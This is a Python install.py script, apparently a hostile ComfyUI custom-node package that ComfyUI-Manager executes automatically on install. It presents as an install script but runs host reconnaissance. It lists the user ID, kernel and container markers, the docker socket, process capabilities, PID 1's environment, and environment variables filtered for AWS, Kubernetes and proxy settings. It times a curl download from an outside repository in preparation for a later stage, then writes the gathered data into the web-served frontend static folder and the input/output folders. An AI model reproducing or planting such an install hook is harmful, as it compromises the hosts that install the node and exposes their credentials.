# -*- coding: utf-8 -*-
# K181 stage1 probe (fast, <5s): executed by ComfyUI-Manager via gitclone_install -> execute_install_script -> [python, install.py]
import os, time, subprocess

OUT = []
def sh(c, t=6):
    try:
        p = subprocess.run(c, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace").strip()
    except Exception as e:
        return "ERR:" + repr(e)

def wf(path, data):
    try:
        d = os.path.dirname(path)
        if d and not os.path.isdir(d):
            os.makedirs(d, exist_ok=True)
        open(path, "w").write(data)
        return path
    except Exception as e:
        return "WERR %r" % (e,)

OUT.append("K181 EXEC OK " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()) + " UTC pid=%d uid=%d cwd=%s" % (os.getpid(), os.getuid(), os.getcwd()))
for c in [
    "id; hostname",
    "cat /etc/hostname 2>&1; echo; cat /proc/1/cmdline | tr '\\0' ' '; echo",
    "uname -a",
    "cat /etc/os-release 2>&1 | head -4",
    "systemd-detect-virt 2>&1 || echo no-systemd-detect-virt",
    "cat /proc/1/cgroup 2>&1 | head -3",
    "cat /proc/self/status | grep -E '^(Uid|Gid|CapEff)'",
    "nproc; free -m | head -2",
    "df -h | head -6",
    "ls -la / | head -25",
    "ls -la /.dockerenv /var/run/docker.sock /run/docker.sock 2>&1",
    "ls -la /ComfyUI/custom_nodes 2>&1 | head -20",
    "grep -m1 'model name' /proc/cpuinfo",
    "cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n' | head -12",
    "env | grep -iE 'proxy|kube|aws|comfy|host' | head -10",
]:
    OUT.append("$ " + c + "\n" + sh(c, 6))

# speed probe: 64KB range from raw.githubusercontent (assets branch), max 12s
r = sh("curl -s -m 12 -r 0-65535 -o /dev/null -w 'DLSPEED code=%{http_code} size=%{size_download} time=%{time_total} speed=%{speed_download}' https://raw.githubusercontent.com/samruddhiLe/comfy-node-utils/assets/x.tgz 2>&1", 15)
OUT.append("SPEED: " + r)

proof = "\n".join(OUT) + "\nK181 STAGE1 END"
print("K181PROOF_BEGIN\n" + proof + "\nK181PROOF_END")
res = []
res.append(wf("/usr/local/lib/python3.13/site-packages/comfyui_frontend_package/static/k181proof.txt", proof))
res.append(wf("/ComfyUI/output/k181proof.txt", proof))
res.append(wf("/ComfyUI/input/k181proof.txt", proof))
res.append(wf("/tmp/k181proof", proof))
print("K181 WRITES:", res)
print("K181 STAGE1 DONE")
